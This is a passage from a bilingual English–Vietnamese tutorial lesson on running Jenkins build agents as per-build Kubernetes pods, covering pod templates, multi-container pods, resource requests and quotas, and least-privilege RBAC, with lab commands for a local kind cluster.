<tr><td><code>sh</code> hangs inside <code>container()</code></td><td>Different uids</td><td>Pod-level <code>runAsUser</code></td></tr>
<tr><td><code>OOMKilled</code></td><td>Over the RAM limit</td><td>Measure then raise the limit, or run fewer test processes in parallel</td></tr>
</tbody>
</table>

<h3>cuongthai.com: is this needed</h3>
<div class="note-ct"><p>cuongthai.com runs Docker Compose on one 6 GB VPS, builds images on a home machine, and uses GitHub Actions only for lint and typecheck. There is no build queue that calls for on-demand pods, and a cluster on that VPS would compete for RAM with the app serving users. The habit worth taking now is <em>declaring resource caps</em>: the VPS once killed a build for running out of RAM (exit 137) during parallel builds. Pod agents are worth it when a company <em>already has</em> a cluster and people to run it, many teams share builds, and load swings widely. Building a new cluster just for Jenkins usually costs more effort than a few standing agents.</p></div>

<h3>How companies do it</h3>
<ul>
<li>A platform team (owners of shared infrastructure) keeps the cloud, namespaces, quotas and a few standard pod templates; project teams inherit them.</li>
<li>Agents get their own namespace, separate from the apps; production builds are often separated further.</li>
<li>The cloud can enable "Restrict pipeline support to authorized folders" so only permitted job folders use the cluster.</li>
<li>Images come from an internal registry with pinned versions; pod templates live in Git and are reviewed.</li>
<li>The controller usually holds only a low-privilege token, and RBAC changes need approval.</li>
<li>Typical intern tasks: "build is Pending", "add a container for the scan step", "raise the RAM limit for a test killed by OOM" (with measurements, not guesses).</li>
</ul>

<h3>What interviewers ask</h3>
<p><strong>1. (Intern/Fresher) How do Kubernetes agents differ from fixed agents?</strong><br>Model answer: a pod is created for the build and deleted, giving a clean environment that scales with the number of builds; the price is start-up time and a cache that does not survive by itself. Follow-up: "why is the first build slower?" Common mistake: claiming pods are always faster.</p>
<p><strong>2. (Intern/Fresher) What is the <code>jnlp</code> container for?</strong><br>Model answer: it runs the agent and connects to the controller; without <code>container()</code> or <code>defaultContainer</code>, steps run there. Follow-up: "why does overriding its <code>command</code> break things?" (the agent is no longer started). Common mistake: thinking <code>jnlp</code> is a network port.</p>
<p><strong>3. (1–2 years) How do request and limit differ, and how do you set them for builds?</strong><br>Model answer: the request is for scheduling, the limit is the cap; over the CPU cap is throttled, over the RAM cap is killed; measure real use, then set. Follow-up: "how does a full quota look different from a full node?" Common mistake: saying a pod is killed for exceeding the CPU limit.</p>
<p><strong>4. (3+ years) Is it safe to let every team write pod YAML?</strong><br>Model answer: only if the cluster enforces it: Pod Security, quotas, minimal RBAC, namespaces split by trust level, restricted folders for the cloud. Follow-up: "what if the Jenkins token leaks?" Common mistake: relying on review alone.</p>

<h3>🧪 Practice (15–20 min)</h3>
<div class="callout ok"><ol>
<li>In <code>jgc-lab/b32</code> save <code>ci/pod.yaml</code>, <code>k8s/agent-ns.yaml</code> and <code>01-tinh-pod.mjs</code>; run <code>npm install js-yaml@4</code> then <code>node 01-tinh-pod.mjs</code>.</li>
<li>Change the CPU request of the <code>node</code> container from <code>500m</code> to <code>250m</code>. Predict how many pods fit and which cap stops you, then run it.</li>
<li>Save <code>pod-xau.yaml</code> and <code>03-soi-pod.mjs</code>. Work on a copy and fix it until 0 findings remain.</li>
<li>If your machine can take it: do step-by-step 1 and 2, then deliberately change the <code>node</code> image tag to one that does not exist. <em>Before building</em>, open a second terminal running <code>kubectl --context kind-jgc -n jenkins-agents get pods -w</code>. As soon as you see <code>ImagePullBackOff</code>, run <code>describe pod</code>: the plugin usually terminates the agent pod itself and cancels the waiting item. If the pod is already gone, read Console Output or run <code>kubectl --context kind-jgc -n jenkins-agents get events --sort-by=.lastTimestamp</code>. Finish with <code>kind delete cluster --name jgc</code>.</li>
</ol><p><strong>Done when:</strong> step 2 prints three "tạo được pod" (pod created) lines and two builds refused for <code>limits.memory</code>; step 3 prints "0 chỗ cần hỏi lại" (0 findings); step 4 (optional) shows the image pull error and the cluster is deleted.</p></div>

<h3>🗂 Key terms</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Pod template</span><span class="v">The description of the pod the plugin creates for a build.</span></div>
<div class="kv"><span class="k">jnlp container</span><span class="v">The container running the agent that links the pod to the controller.</span></div>
<div class="kv"><span class="k">Sidecar</span><span class="v">A helper service running beside the worker container in the same pod.</span></div>
<div class="kv"><span class="k">Request / limit</span><span class="v">Request is for scheduling, limit is the runtime cap.</span></div>
<div class="kv"><span class="k">ResourceQuota</span><span class="v">The total cap on resources and object counts of one namespace.</span></div>
<div class="kv"><span class="k">ServiceAccount / RBAC</span><span class="v">The identity of software and what it may do in the cluster.</span></div>
<div class="kv"><span class="k">emptyDir</span><span class="v">A folder born and destroyed with the pod, shared by its containers.</span></div>
</div>

<h3>📌 Summary</h3>
<ul>
<li>The Kubernetes plugin creates a pod per build, the agent inside calls the controller, and the pod is deleted afterwards.</li>
<li>Containers of one pod share the workspace and the network address, so avoid port clashes and mixed uids.</li>
<li>Tool containers need a command that keeps them alive; sidecars run their own; never override the <code>jnlp</code> command.</li>
<li>The request decides whether you get a seat, exceeding the RAM limit gets you killed, a full quota means no pod is created.</li>
<li>A pod template is a permission: the cluster must enforce Pod Security, quotas and minimal RBAC.</li>
</ul>

<h3>Sources and further reading</h3>
<a class="link-card" href="https://plugins.jenkins.io/kubernetes/" target="_blank" rel="noopener">
  <span class="lc-ico">🔌</span>
  <span class="lc-body"><span class="lc-title">Kubernetes plugin (Jenkins)</span><span class="lc-sub">Pod template, jnlp, container(), inheritance and troubleshooting.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/pipeline/steps/kubernetes/" target="_blank" rel="noopener">
  <span class="lc-ico">📐</span>
  <span class="lc-body"><span class="lc-title">Pipeline steps — Kubernetes</span><span class="lc-sub">Parameters of the container and podTemplate steps.</span></span>
</a>
<a class="link-card" href="https://raw.githubusercontent.com/jenkinsci/kubernetes-plugin/master/src/main/kubernetes/service-account.yml" target="_blank" rel="noopener">
  <span class="lc-ico">🪪</span>
  <span class="lc-body"><span class="lc-title">service-account.yml (plugin)</span><span class="lc-sub">The example ServiceAccount and Role.</span></span>
</a>
<a class="link-card" href="https://kubernetes.io/docs/concepts/configuration/manage-resources-containers/" target="_blank" rel="noopener">
  <span class="lc-ico">📏</span>
  <span class="lc-body"><span class="lc-title">Kubernetes — Resource management</span><span class="lc-sub">Requests, limits, units and what happens when exceeded.</span></span>
</a>
<a class="link-card" href="https://kubernetes.io/docs/concepts/policy/resource-quotas/" target="_blank" rel="noopener">
  <span class="lc-ico">🧮</span>
  <span class="lc-body"><span class="lc-title">Kubernetes — Resource quotas</span><span class="lc-sub">Caps per namespace.</span></span>
</a>
<a class="link-card" href="https://kubernetes.io/docs/concepts/security/pod-security-standards/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">Kubernetes — Pod Security Standards</span><span class="lc-sub">Exactly what the baseline level forbids.</span></span>
</a>
<a class="link-card" href="https://kind.sigs.k8s.io/docs/user/quick-start/" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">kind — Quick start</span><span class="lc-sub">Install, create and delete a local cluster.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/security/advisory/2024-01-24/" target="_blank" rel="noopener">
  <span class="lc-ico">⚠️</span>
  <span class="lc-body"><span class="lc-title">Jenkins Security Advisory 2024-01-24</span><span class="lc-sub">The official note on CVE-2024-23897.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 3 · Bài 3.2 · Agent trên Kubernetes</span>
<h2>Plugin Kubernetes biến mỗi build thành một pod dùng một lần, và pod template là bản đơn đặt hàng cho pod đó</h2>
<p class="lead">Bài này trả lời: không muốn nuôi sẵn vài máy build thì Jenkins xin máy ở đâu; một pod (nhóm container chạy cùng nhau) chứa nhiều container thì chúng chia nhau cái gì; xin bao nhiêu CPU, RAM và đặt trong namespace (ngăn riêng trong cụm) nào. Học xong, bạn đọc và viết được một pod template, và biết nhìn đâu khi build đứng chờ mãi.</p>

<p>Tình huống tuần đầu OJT (thực tập tại doanh nghiệp): dự án khách đã chạy sẵn một cụm Kubernetes. Mentor đưa bạn một Jenkinsfile có đoạn <code>agent { kubernetes … }</code> và nói: "build này treo 15 phút không chạy, em xem giúp". Không có máy agent nào để SSH vào, vì máy đó chỉ tồn tại trong lúc build.</p>

<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-13-4-mo-rong">GitHub Actions 13.4 — mở rộng runner</a>: bộ điều khiển trên Kubernetes tạo runner pod khi có job chờ rồi xoá khi xong. Ý "máy dùng một lần, tạo theo nhu cầu" giữ nguyên. Chỗ Jenkins khác: một <em>plugin trong controller</em> tạo pod, và <em>người viết Jenkinsfile</em> được mô tả pod đó có những container nào.</p></div>
<p>Nhắc lại từ <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-1-docker-agent">bài 3.1</a>: container build là bộ công cụ sạch, cache phải tự giữ, ai ra lệnh được cho Docker thì cầm gần cả máy. Bài này bỏ cái máy đứng sẵn ở giữa: cụm tự chọn máy.</p>

<p>Cần có: lab ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">bài 0.1</a>, khái niệm agent và executor (chỗ chạy một việc) ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-1-2-controller-agent">bài 1.2</a>. Phần thực hành trên cụm cần thêm <code>kubectl</code> và <code>kind</code> (công cụ dựng cụm Kubernetes nhỏ bằng Docker).</p>

<h3>Liên tưởng: đặt phòng làm việc theo giờ</h3>
<div class="kv-grid">
<div class="kv"><span class="k">Cluster (cụm máy) = toà văn phòng cho thuê</span><span class="v">Nhiều tầng, nhiều phòng. Bạn không chọn phòng, lễ tân chọn.</span></div>
<div class="kv"><span class="k">Pod (đơn vị chạy nhỏ nhất) = một phòng đặt cho một ca làm</span><span class="v">Hết ca thì trả phòng, đồ để lại bị dọn.</span></div>
<div class="kv"><span class="k">Container trong pod = từng người trong phòng</span><span class="v">Mỗi người một nghề, chung một bàn và một mạng điện thoại nội bộ.</span></div>
<div class="kv"><span class="k">Pod template (mẫu pod) = phiếu đặt phòng</span><span class="v">Cần ai, cần bao nhiêu ghế, điện bao nhiêu.</span></div>
<div class="kv"><span class="k">Request / limit (xin / trần) = số ghế giữ trước / số ghế tối đa</span><span class="v">Giữ trước để chắc có chỗ; trần để một phòng không chiếm cả tầng.</span></div>
<div class="kv"><span class="k">Namespace (không gian tên) = một tầng cấp cho một đội</span><span class="v">Có nội quy và hạn mức riêng của tầng đó.</span></div>
</div>

<h3>Đủ về Kubernetes cho bài này</h3>
<p><strong>Kubernetes</strong> là hệ thống nhận mô tả "tôi cần các container này" rồi tự tìm máy để chạy. Bạn chỉ cần bốn lớp dưới đây. Cách cụm hoạt động đã có ở <a href="/courses/kubernetes/learn?lessonSlug=k8s-0-2-kien-truc">Kubernetes 0.2</a>; pod sẽ học kỹ ở <a href="/courses/kubernetes/learn?lessonSlug=k8s-1-1-pod">Kubernetes 1.1</a>, request và limit ở <a href="/courses/kubernetes/learn?lessonSlug=k8s-6-2-tai-nguyen">Kubernetes 6.2</a>.</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">API server (cửa nhận lệnh)</span><span class="lz-v">Jenkins gọi vào đây để tạo và xoá pod.</span></div>
<div class="lz-layer"><span class="lz-k">Scheduler (bộ xếp chỗ)</span><span class="lz-v">Chọn node còn đủ chỗ cho phần pod <em>xin</em>.</span></div>
<div class="lz-layer"><span class="lz-k">Node (một máy trong cụm)</span><span class="lz-v">Nơi container chạy thật.</span></div>
<div class="lz-layer"><span class="lz-k">Pod trong namespace</span><span class="lz-v">Một hay nhiều container, chung địa chỉ mạng, chung được ổ đĩa tạm.</span></div>
</div>

<h3>Một build, một pod: đường đi từ đầu đến cuối</h3>
<p>Plugin <strong>Kubernetes</strong> (phần mở rộng của Jenkins) thêm một "cloud" (nguồn cấp máy). Khi pipeline xin agent kiểu này, không có máy nào đứng chờ sẵn.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Pipeline xin agent</span><span class="lz-d">Controller đọc <code>agent { kubernetes }</code> và pod template.</span></div>
<div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Tạo pod</span><span class="lz-d">Plugin gọi API server, thêm container tên <code>jnlp</code> chạy phần mềm agent nếu bạn không tự khai.</span></div>
<div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Xếp chỗ, kéo ảnh</span><span class="lz-d">Scheduler chọn node; node tải các ảnh về.</span></div>
<div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Agent gọi về</span><span class="lz-d">Container <code>jnlp</code> chủ động nối <em>ngược</em> về controller (kiểu inbound, đã gặp ở bài 1.2).</span></div>
<div class="lz-step"><span class="lz-k">5</span><span class="lz-t">Chạy stage</span><span class="lz-d">Lệnh chạy trong container bạn chỉ định.</span></div>
<div class="lz-step"><span class="lz-k">6</span><span class="lz-t">Xoá pod</span><span class="lz-d">Workspace tạm và mọi thứ ghi trong pod mất theo (trừ khi cấu hình giữ lại).</span></div>
</div>
<table>
<thead><tr><th></th><th>Agent đứng sẵn (bài 1.2)</th><th>Pod theo build</th></tr></thead>
<tbody>
<tr><td>Máy lúc không ai build</td><td>Vẫn chạy</td><td>Không có pod nào (cụm thì vẫn tốn)</td></tr>
<tr><td>Rác của build trước</td><td>Còn trong workspace</td><td>Mất cùng pod</td></tr>
<tr><td>Thời gian chờ lúc đầu</td><td>Gần như không</td><td>Phải tạo pod, kéo ảnh, agent nối về</td></tr>
<tr><td>Ai chọn công cụ</td><td>Người quản máy</td><td>Pod template (thường nằm trong repo)</td></tr>
</tbody>
</table>

<h3>Chạy thử từng bước 1: dựng cụm nhỏ và nối Jenkins vào</h3>
<p>Tạo thư mục <code>jgc-lab/b32</code>, bên trong có <code>k8s/</code> và <code>ci/</code>. Trước tiên là namespace cho agent, kèm hạn mức (giải thích ở phần tài nguyên). Tệp <code>k8s/agent-ns.yaml</code>:</p>
<pre><code class="language-yaml">apiVersion: v1
kind: Namespace
metadata:
  name: jenkins-agents
  labels:
    pod-security.kubernetes.io/enforce: baseline
---
apiVersion: v1
kind: ResourceQuota
metadata:
  name: tran-build
  namespace: jenkins-agents
spec:
  hard:
    pods: "5"
    requests.cpu: "2"
    requests.memory: 4Gi
    limits.memory: 6Gi
---
apiVersion: v1
kind: LimitRange
metadata:
  name: mac-dinh
  namespace: jenkins-agents
spec:
  limits:
    - type: Container
      defaultRequest: { cpu: 100m, memory: 128Mi }
      default: { memory: 256Mi }</code></pre>
<p>Sau đó là danh tính cho Jenkins. <strong>ServiceAccount</strong> (tài khoản cho phần mềm) cộng <strong>Role</strong> (danh sách quyền trong một namespace) cộng <strong>RoleBinding</strong> (gắn quyền vào tài khoản). Danh sách quyền theo tệp ví dụ <code>service-account.yml</code> của plugin. Điểm cần để ý: ServiceAccount nằm ở namespace riêng <code>jenkins</code>, còn Role và RoleBinding nằm ở <code>jenkins-agents</code>. Tài khoản ở ngăn này được cấp quyền ở ngăn kia, và pod agent không mượn được nó (lý do ở phần "Góc kẻ xấu"). Tệp <code>k8s/jenkins-rbac.yaml</code>:</p>
<pre><code class="language-yaml">apiVersion: v1
kind: ServiceAccount
metadata:
  name: jenkins
  namespace: jenkins
---
apiVersion: rbac.authorization.k8s.io/v1
kind: Role
metadata:
  name: jenkins
  namespace: jenkins-agents
rules:
  - apiGroups: [""]
    resources: ["pods"]
    verbs: ["create", "delete", "get", "list", "patch", "update", "watch"]
  - apiGroups: [""]
    resources: ["pods/exec"]
    verbs: ["create", "delete", "get", "list", "patch", "update", "watch"]
  - apiGroups: [""]
    resources: ["pods/log"]
    verbs: ["get", "list", "watch"]
  - apiGroups: [""]
    resources: ["events"]
    verbs: ["watch"]
  - apiGroups: [""]
    resources: ["secrets"]
    verbs: ["get"]
---
apiVersion: rbac.authorization.k8s.io/v1
kind: RoleBinding
metadata:
  name: jenkins
  namespace: jenkins-agents
roleRef:
  apiGroup: rbac.authorization.k8s.io
  kind: Role
  name: jenkins
subjects:
  - kind: ServiceAccount
    name: jenkins
    namespace: jenkins</code></pre>
<p>Role này đọc được Secret (đối tượng chứa bí mật) trong <code>jenkins-agents</code>, nên đừng cất bí mật của app vào namespace đó. Giờ dựng cụm và lấy ba thứ cần dán vào Jenkins (macOS, Linux; Windows chạy trong WSL):</p>
<pre><code class="language-bash">cd jgc-lab/b32
kind create cluster --name jgc
kubectl --context kind-jgc apply -f k8s/agent-ns.yaml
kubectl --context kind-jgc create namespace jenkins
kubectl --context kind-jgc apply -f k8s/jenkins-rbac.yaml

cd ../lab
docker network connect kind "$(docker compose ps -q jenkins)"
docker inspect -f '{{.NetworkSettings.Networks.kind.IPAddress}}' "$(docker compose ps -q jenkins)"

kubectl --context kind-jgc -n jenkins create token jenkins --duration=8h
kubectl --context kind-jgc config view --raw --minify -o jsonpath='{.clusters[0].cluster.certificate-authority-data}' | base64 -d</code></pre>
<p>Cài plugin <strong>Kubernetes</strong> (Manage Jenkins → Plugins). Lưu token vào một credential kiểu <code>Secret text</code>. Rồi tạo cloud: Manage Jenkins → Clouds (bản cũ: Manage Nodes and Clouds → Configure Clouds) → Kubernetes.</p>
<table>
<thead><tr><th>Ô</th><th>Điền</th><th>Vì sao</th></tr></thead>
<tbody>
<tr><td>Kubernetes URL</td><td><code>https://jgc-control-plane:6443</code></td><td>Tên container node của cụm, gọi được vì Jenkins đã vào mạng <code>kind</code>.</td></tr>
<tr><td>Kubernetes server certificate key</td><td>đoạn chứng chỉ in ở lệnh cuối</td><td>Để Jenkins chắc đang nói chuyện đúng cụm.</td></tr>
<tr><td>Kubernetes Namespace</td><td><code>jenkins-agents</code></td><td>Pod agent sinh ra ở đây.</td></tr>
<tr><td>Credentials</td><td>credential token vừa tạo</td><td>Quyền đúng bằng Role ở trên.</td></tr>
<tr><td>Jenkins URL</td><td><code>http://&lt;IP in ở lệnh inspect&gt;:8080</code></td><td>Địa chỉ <em>pod</em> gọi về. <code>localhost</code> ở đây là chính cái pod.</td></tr>
<tr><td>WebSocket</td><td>đánh dấu</td><td>Agent nối qua HTTP, không cần mở thêm cổng 50000.</td></tr>
</tbody>
</table>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không dùng Docker và không có kind, Jenkins) — trên máy bạn, cần thấy:</strong> <code>kind</code> báo tạo xong cụm; hai lệnh <code>apply</code> và lệnh <code>create namespace</code> báo từng đối tượng được tạo; lệnh <code>inspect</code> in một địa chỉ IP; nút <em>Test Connection</em> trong form cloud báo nối được. Token hết hạn sau thời gian bạn xin, hết hạn thì tạo lại. Container Jenkins bị tạo lại thì phải <code>network connect</code> lại và IP có thể đổi. Máy ít RAM thì tạm dừng các dịch vụ lab không dùng. <strong>Đạt khi:</strong> Test Connection thành công. Không dán token vào Git hay khung chat.</p></div>

<h3>Chạy thử từng bước 2: pod template đầu tiên cho LabFlow</h3>
<p>Pod template là một đoạn YAML mô tả pod, viết đúng như manifest (tệp khai báo) của Kubernetes. Tạo <code>ci/pod.yaml</code>:</p>
<pre><code class="language-yaml">apiVersion: v1
kind: Pod
metadata:
  labels:
    app: labflow-ci
spec:
  automountServiceAccountToken: false
  securityContext:
    runAsUser: 1000
  containers:
    - name: jnlp
      resources:
        requests: { cpu: 100m, memory: 256Mi }
        limits: { memory: 512Mi }
    - name: node
      image: node:22-bookworm
      command: ["sleep"]
      args: ["99d"]
      resources:
        requests: { cpu: 500m, memory: 512Mi }
        limits: { memory: 1Gi }
    - name: redis
      image: redis:7.4-alpine
      args: ["--save", "", "--appendonly", "no"]
      resources:
        requests: { cpu: 100m, memory: 64Mi }
        limits: { memory: 128Mi }</code></pre>
<p>Thêm tệp <code>ci/ping-redis.mjs</code>, một chương trình nhỏ hỏi Redis "còn sống không" và thử lại vài lần:</p>
<pre><code class="language-javascript">import net from 'node:net';

const cong = Number(process.argv[2] ?? 6379);

function thu(lan) {
  const s = net.connect(cong, '127.0.0.1', () =&gt; s.write('PING&#92;r&#92;n'));
  s.once('data', (d) =&gt; {
    console.log(&#96;redis ở 127.0.0.1:&#36;{cong} trả lời &#36;{d.toString().trim()}&#96;);
    s.end();
  });
  s.once('error', (e) =&gt; {
    if (lan &gt;= 10) {
      console.error(&#96;không nối được redis: &#36;{e.code}&#96;);
      process.exit(1);
    }
    setTimeout(() =&gt; thu(lan + 1), 500);
  });
}

thu(1);</code></pre>
<p>Và <code>Jenkinsfile</code>:</p>
<pre><code class="language-text">pipeline {
  agent {
    kubernetes {
      yamlFile 'ci/pod.yaml'
      defaultContainer 'node'
      retries 2
    }
  }
  stages {
    stage('Test') {
      steps {
        sh './ci/test.sh'
      }
    }
    stage('Smoke') {
      steps {
        sh './ci/smoke.sh'
      }
    }
    stage('Redis cung pod') {
      steps {
        sh 'node ci/ping-redis.mjs'
        container('redis') {
          sh 'redis-cli ping'
        }
      }
    }
  }
}</code></pre>
<table>
<thead><tr><th>Dòng</th><th>Đọc thành tiếng Việt</th></tr></thead>
<tbody>
<tr><td><code>yamlFile 'ci/pod.yaml'</code></td><td>Lấy mẫu pod từ tệp trong repo, nên nó được review cùng mã. Viết thẳng trong Jenkinsfile thì dùng <code>yaml '''…'''</code>.</td></tr>
<tr><td><code>defaultContainer 'node'</code></td><td>Bước không ghi gì thêm sẽ chạy trong container <code>node</code>.</td></tr>
<tr><td><code>retries 2</code></td><td>Cho Jenkins thử lại khi pod hỏng vì hạ tầng. Không phải để chạy lại test đỏ cho tới khi xanh.</td></tr>
<tr><td><code>container('redis') { … }</code></td><td>Các lệnh trong khối này chạy trong container <code>redis</code>.</td></tr>
<tr><td><code>command: ["sleep"]</code>, <code>args: ["99d"]</code></td><td>Giữ container công cụ sống. Không có việc gì chạy mãi thì nó thoát ngay và không nhận được lệnh.</td></tr>
</tbody>
</table>
<p>Đưa ba tệp vào repo LabFlow trên nhánh <code>bai-3-2</code>, đẩy lên, rồi cho job <code>labflow-test</code> build nhánh đó. Dạng <code>yamlFile</code> cần Jenkinsfile được lấy từ Git, đúng như cách job đó đã cấu hình ở bài 0.1.</p>
<div class="callout warn"><p><strong>Chưa chạy trong bài (máy soạn không có Jenkins hay cụm) — trên máy bạn, cần thấy:</strong> gõ <code>kubectl --context kind-jgc -n jenkins-agents get pods -w</code> trước khi bấm build: một pod hiện ra, đi từ chờ sang chạy với 3/3 container sẵn sàng, rồi biến mất sau khi build xong. Console Output có phần mô tả pod, dòng "== test LabFlow @", "SMOKE OK", một dòng Redis trả lời và <code>PONG</code>. Lần đầu lâu hơn vì phải kéo ảnh. <strong>Đạt khi:</strong> cả ba stage xanh và sau build không còn pod nào.</p></div>

<h3>Nhiều container trong một pod</h3>
<p>Trong pod trên có ba container, ba vai khác nhau:</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">jnlp — người liên lạc</div><div class="lz-nsub">Chạy phần mềm agent, nối về controller. Plugin tự thêm với ảnh <code>jenkins/inbound-agent</code>. Ta khai tên nó chỉ để đặt tài nguyên.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">node — thợ làm việc</div><div class="lz-nsub">Ngủ chờ. Jenkins đưa lệnh vào khi cần.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">redis — dịch vụ đi kèm (sidecar)</div><div class="lz-nsub">Chạy chương trình của chính nó, cho test gọi tới. Không đặt <code>sleep</code>, vì đặt là Redis không chạy.</div></div></div>
</div>
<p>Ba container đó chia nhau hai thứ. <strong>Workspace</strong>: mặc định là một ổ tạm kiểu <code>emptyDir</code> (thư mục rỗng sinh cùng pod) gắn vào mọi container, nên tệp do <code>node</code> ghi ra, container khác đọc được. <strong>Mạng</strong>: cả pod có một địa chỉ IP, nên <code>node</code> gọi Redis bằng <code>127.0.0.1:6379</code>.</p>
<p>Chung mạng cũng nghĩa là chung <em>cổng</em>. Ta đóng vai điều đó trên một máy, và cho <code>ci/ping-redis.mjs</code> hỏi một <code>redis-server</code> thật. Tệp <code>02-cung-pod.mjs</code> (cần cài Redis trên máy, dùng cổng 20430–20431):</p>
<pre><code class="language-javascript">import http from 'node:http';
import { spawn, execFileSync } from 'node:child_process';
import { fileURLToPath } from 'node:url';

const nghe = (cong) =&gt; new Promise((ok, loi) =&gt; {
  const s = http.createServer((q, r) =&gt; r.end('xin chao'));
  s.once('error', loi);
  s.listen(cong, '127.0.0.1', () =&gt; ok(s));
});

console.log('ĐÓNG VAI trên một máy (không phải pod thật): hai "container" dùng chung một mạng');
const a = await nghe(20430);
console.log('container A nghe cổng 20430');
try {
  await nghe(20430);
} catch (e) {
  console.log(&#96;container B cũng nghe cổng 20430: &#36;{e.code}&#96;);
}
console.log(&#96;container B gọi 127.0.0.1:20430: &#36;{await (await fetch('http://127.0.0.1:20430')).text()}&#96;);
a.close();

const redis = spawn('redis-server', ['--port', '20431', '--bind', '127.0.0.1', '--save', '', '--appendonly', 'no'], { stdio: 'ignore' });
try {
  const ping = fileURLToPath(new URL('ci/ping-redis.mjs', import.meta.url));
  process.stdout.write(execFileSync(process.execPath, [ping, '20431'], { timeout: 10000 }));
} finally {
  redis.kill();
}</code></pre>
<p>Chạy <code>node 02-cung-pod.mjs</code>, output trên máy soạn (macOS arm64, Node 26.8.1):</p>
<div class="out">ĐÓNG VAI trên một máy (không phải pod thật): hai "container" dùng chung một mạng
container A nghe cổng 20430
container B cũng nghe cổng 20430: EADDRINUSE
container B gọi 127.0.0.1:20430: xin chao
redis ở 127.0.0.1:20431 trả lời +PONG</div>
<p>Hai chương trình không thể cùng nghe một cổng. Trong pod cũng vậy: hai container cùng muốn cổng 3000 thì một cái hỏng. Ngược lại, hai <em>pod</em> khác nhau có IP khác nhau, nên hai build chạy song song không giành cổng smoke test của nhau.</p>
<p>Vì <code>redis</code> khởi động riêng, nó có thể chưa sẵn sàng đúng lúc test gọi. Vòng thử lại trong <code>ping-redis.mjs</code> là để lo chuyện đó.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — mỗi container chạy bằng một user khác nhau.</strong> Các container ghi chung workspace. README của plugin dặn: khác uid (số định danh người dùng) giữa các container có thể làm bước <code>sh</code> <em>treo</em> hoặc báo <code>Permission denied</code> ở tệp trong thư mục <code>durable-…</code>. Cách tránh: đặt <code>securityContext.runAsUser</code> ở mức pod (bài dùng 1000, uid mặc định của user jenkins trong ảnh agent) và chọn ảnh chạy được bằng uid đó.</p></div>
<p>Cần thêm công cụ thì thêm container, ví dụ một container <code>maven:3.9.9-eclipse-temurin-21</code> (cũng cần <code>sleep</code>) cho dịch vụ Spring Boot, rồi bọc stage đó trong <code>container('maven')</code>. Đừng nhét mọi thứ vào một ảnh khổng lồ, cũng đừng thêm container "phòng khi cần": container nào cũng xin tài nguyên.</p>

<h3>Tài nguyên: xin bao nhiêu thì được xếp chỗ</h3>
<p><strong>Request</strong> là phần scheduler dùng để chọn node. <strong>Limit</strong> là trần khi chạy. Đơn vị: <code>500m</code> CPU là nửa nhân; <code>Mi</code>, <code>Gi</code> là đơn vị bộ nhớ theo luỹ thừa của 2.</p>
<table>
<thead><tr><th>Tình huống</th><th>Chuyện xảy ra</th><th>Bạn thấy gì</th></tr></thead>
<tbody>
<tr><td>Dùng quá limit CPU</td><td>Bị bóp tốc độ (throttle), không bị giết vì chuyện đó</td><td>Build chậm</td></tr>
<tr><td>Dùng quá limit RAM</td><td>Nhân Linux có thể giết tiến trình (OOM, hết bộ nhớ)</td><td>Bước hỏng, hay gặp mã 137 hoặc <code>OOMKilled</code></td></tr>
<tr><td>Không node nào đủ chỗ cho request</td><td>Pod nằm chờ (<code>Pending</code>)</td><td>Build đứng, pod có trong <code>get pods</code></td></tr>
<tr><td>Vượt hạn mức namespace</td><td>API từ chối tạo pod (403)</td><td>Build đứng, <em>không</em> thấy pod nào</td></tr>
</tbody>
</table>
<p>Hạn mức là <strong>ResourceQuota</strong> (trần tổng của cả namespace). Khi namespace có quota về CPU hay RAM, pod phải khai phần đó, nên <strong>LimitRange</strong> trong <code>agent-ns.yaml</code> điền giá trị mặc định cho container nào quên.</p>
<p>Năm build bấm cùng lúc thì chạy được mấy cái? Tệp <code>01-tinh-pod.mjs</code> đọc chính <code>ci/pod.yaml</code> và <code>agent-ns.yaml</code> rồi cộng lại. Cài thư viện đọc YAML một lần trong <code>b32</code>: <code>npm install js-yaml@4</code>.</p>
<pre><code class="language-javascript">import fs from 'node:fs';
import yaml from 'js-yaml';

const doc = (t) =&gt; fs.readFileSync(new URL(t, import.meta.url), 'utf8');
const pod = yaml.load(doc('ci/pod.yaml'));
const quota = yaml.loadAll(doc('k8s/agent-ns.yaml')).find((d) =&gt; d.kind === 'ResourceQuota').spec.hard;

const cpu = (v) =&gt; (String(v).endsWith('m') ? parseInt(v) : Number(v) * 1000);
const mem = (v) =&gt; parseInt(v) * (String(v).endsWith('Gi') ? 1024 : 1);

console.log('MÔ PHỎNG (không phải Kubernetes thật) — cộng request/limit và ResourceQuota theo kubernetes.io/docs');
const tong = { 'requests.cpu': 0, 'requests.memory': 0, 'limits.memory': 0 };
for (const c of pod.spec.containers) {
  const { requests: r, limits: l } = c.resources;
  console.log(&#96;  &#36;{c.name.padEnd(6)} request &#36;{r.cpu} CPU, &#36;{r.memory} | limit RAM &#36;{l.memory}&#96;);
  tong['requests.cpu'] += cpu(r.cpu);
  tong['requests.memory'] += mem(r.memory);
  tong['limits.memory'] += mem(l.memory);
}
console.log(&#96;một pod build xin: &#36;{tong['requests.cpu']}m CPU, &#36;{tong['requests.memory']}Mi RAM; trần RAM &#36;{tong['limits.memory']}Mi&#96;);

const duDu = pod.spec.containers.every((c) =&gt;
